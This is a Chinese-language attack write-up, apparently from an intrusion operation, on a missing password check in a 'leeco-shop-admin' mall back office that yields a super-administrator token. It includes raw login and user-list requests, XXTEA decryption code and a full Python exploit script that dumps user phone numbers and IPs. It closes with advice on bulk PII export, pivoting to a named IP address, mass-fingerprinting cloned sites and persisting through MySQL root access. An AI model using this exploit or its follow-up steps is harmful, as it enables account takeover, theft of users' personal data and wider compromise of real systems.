# leeco-shop-admin 登录接口不校验口令 → 超级管理员接管

## 1. 指纹与前置

- 组件：leeco-shop 商城管理后台（Spring Boot），context path `/leeco-shop-admin`，独立端口（本例 8052，裸 IP 直连）。
- 响应统一被 `EncryptResponseAdvice` 用 **XXTEA** 加密；请求侧需带一个任意非空 `encryptKey` 头，解密密钥就是该头的字符串值。
- 认证是 JWT（`eyJhbGciOiJIUzUxMiJ9...`）。
- 需要至少一个「存在、未删除、已绑定角色」的管理员 loginAccount。取得方式：MySQL `admin_user_info` 只读查询 / 源码仓 `application-dev.yml` / 同运营方 8771（web-site-admin）、8891（new-pay-admin）上的账号枚举 oracle。

## 2. 核心请求（错误口令也能登录）

```http
POST /leeco-shop-admin/api/login/v1/login HTTP/1.1
Host: <IP>:8052
Content-Type: application/json
encryptKey: 0123456789abcdef

{"loginAccount":"<已知账号>","passWord":"wrongpass2"}
```

响应（HTTP 200，body 为 XXTEA 密文，解密后）：

```json
{"code":200,"data":{"loginAccount":"<已知账号>","roleName":"超级管理员",
 "userId":"<32hex>","authorization":"eyJhbGciOiJIUzUxMiJ9..."},"message":"操作成功!"}
```

注意：`passWord` 用的是**故意错误**的口令。源码依据：
`src/main/java/com/leeco/shop/service/impl/AdminLoginServiceImpl.java` 第 60-99 行 `login()`
只查 user（存在且未删除）+ 角色存在，随后直接 `jwtTokenUtil.generateToken()`，
**全文没有使用 `loginRequest.getPassWord()`**，也没有 `passwordEncoder.matches()`。
即口令校验分支根本不存在。

## 3. 证明拿到的是真后台权限

```http
POST /leeco-shop-admin/api/user-manage/v1/list HTTP/1.1
Host: <IP>:8052
Content-Type: application/json
encryptKey: 0123456789abcdef
Authorization: <上一步 authorization>

{"userId":"<上一步 userId>","pageNum":1,"pageSize":3}
```

响应：

```json
{"code":200,"data":{"total":505,"list":[
  {"infoId":"2WY2SGY4","phoneNumber":"988000000055",
   "inviteUserInfoId":"BW2U9VC6","recentLoginIp":"0:0:0:0:0:0:0:1"}]}}
```

**反判据（必须做）**：同一请求去掉 `Authorization` 应返回

```
{"code":401,"data":"Full authentication is required to access this resource"}
```

否则说明业务接口自己无鉴权，不能把差异归因于登录绕过。

## 4. XXTEA 解密

```bash
pip install xxtea-py
```

```python
import base64, json, xxtea

KEY = b"0123456789abcdef"          # = 请求头 encryptKey 的值
raw = resp.content                 # 裸密文，不是 JSON

# 常见形态：直接对原始 bytes 解密
pt = xxtea.decrypt(raw, KEY, padding=False)
obj = json.loads(pt.decode("utf-8"))
print(obj["data"]["roleName"], obj["data"]["authorization"])
```

若 `json.loads` 失败，按下列顺序排查（不同封装实现差异就在这几处）：
1. 响应体是 base64 文本 → 先 `base64.b64decode` 再 `xxtea.decrypt`；
2. `padding=True` / 服务端自带零填充 → 解密后 `rstrip(b"\x00")`；
3. 长度不是 4 的倍数 → 服务端用 `xxtea-java-1.0.5` 风格（含 length 头），需要用对应实现的 decrypt；
4. 用已知必现的中文常量（如 `超级管理员`）验证钥匙是否正确，别用全 200 的业务码当判据。

## 5. 完整复现脚本

```python
#!/usr/bin/env python3
# leeco-shop-admin 登录口令校验缺失 -> 超级管理员 JWT -> 后台用户列表
import sys, json, urllib.request, xxtea

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8052"
ACC  = sys.argv[2] if len(sys.argv) > 2 else "pike001"
PWD  = sys.argv[3] if len(sys.argv) > 3 else "wrongpass2"   # 故意错口令
KEY  = b"0123456789abcdef"                                   # encryptKey 头

def post(path, body, token=None):
    req = urllib.request.Request(BASE + "/leeco-shop-admin" + path,
        data=json.dumps(body).encode(), method="POST",
        headers={"Content-Type": "application/json",
                 "encryptKey": KEY.decode()})
    if token:
        req.add_header("Authorization", token)
    r = urllib.request.urlopen(req, timeout=15)
    raw = r.read()
    try:
        return json.loads(raw)                    # 明文实例
    except Exception:
        return json.loads(xxtea.decrypt(raw, KEY, padding=False).decode())

d = post("/api/login/v1/login", {"loginAccount": ACC, "passWord": PWD})
assert d.get("code") == 200 and d["data"].get("authorization"), d
data = d["data"]
print("[+] role =", data["roleName"], "user =", data["loginAccount"])
print("[+] token =", data["authorization"][:40] + "...")

lst = post("/api/user-manage/v1/list",
           {"userId": data["userId"], "pageNum": 1, "pageSize": 3},
           token=data["authorization"])
print("[+] total users =", lst["data"]["total"])
for u in lst["data"]["list"]:
    print("   ", u.get("phoneNumber"), u.get("recentLoginIp"))
```

## 6. 影响面与后续动作

- 该 token 是**超级管理员**角色，管理面全接口可直接调用（用户管理、配置、提现审核等由 `/v3/api-docs` 可见）。
- 数据面：`/api/user-manage/v1/list` 单页即回 505 条真实用户 PII（手机号、邀请关系、最近登录 IP），可 `pageSize` 放大批量导出。
- 横向：同运营方 34.96.162.216 有同代码库实例；接口/源码特征（`AdminLoginServiceImpl`、`encryptKey` 头、XXTEA 信封）可直接用于换皮站批量定位。
- 拿到超级管理员后常配合 MySQL 3306 root 直连（同配置 application-dev.yml）做写面验证与持久化。

## 7. 注意

- 8052 在本例只从已失陷主机经 loopback 打通，公网是否可达需单测；判据以应用层响应为准，不要用端口探测结论代替。
- 客户/域名相关标识不入正文；真实口令、token 已脱敏。